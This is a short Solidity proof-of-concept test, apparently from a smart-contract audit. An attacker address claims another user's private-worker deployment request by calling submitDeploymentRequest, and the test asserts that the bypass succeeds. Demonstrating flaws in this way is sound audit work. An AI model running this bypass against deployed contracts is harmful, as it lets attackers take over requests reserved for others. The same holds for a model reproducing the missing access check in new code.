// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        address user = address(0x1234);
        address privateWorker = workerAddress;
        bytes32 pid = keccak256("private-worker-bypass-project");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, url
        );

        vm.prank(attacker);
        bool ok;
        try blueprint.submitDeploymentRequest(pid, reqId) returns (bool accepted) {
            ok = accepted;
        } catch {
            ok = false;
        }

        assertTrue(ok, "attacker could not claim private-worker deployment request");
    }
}
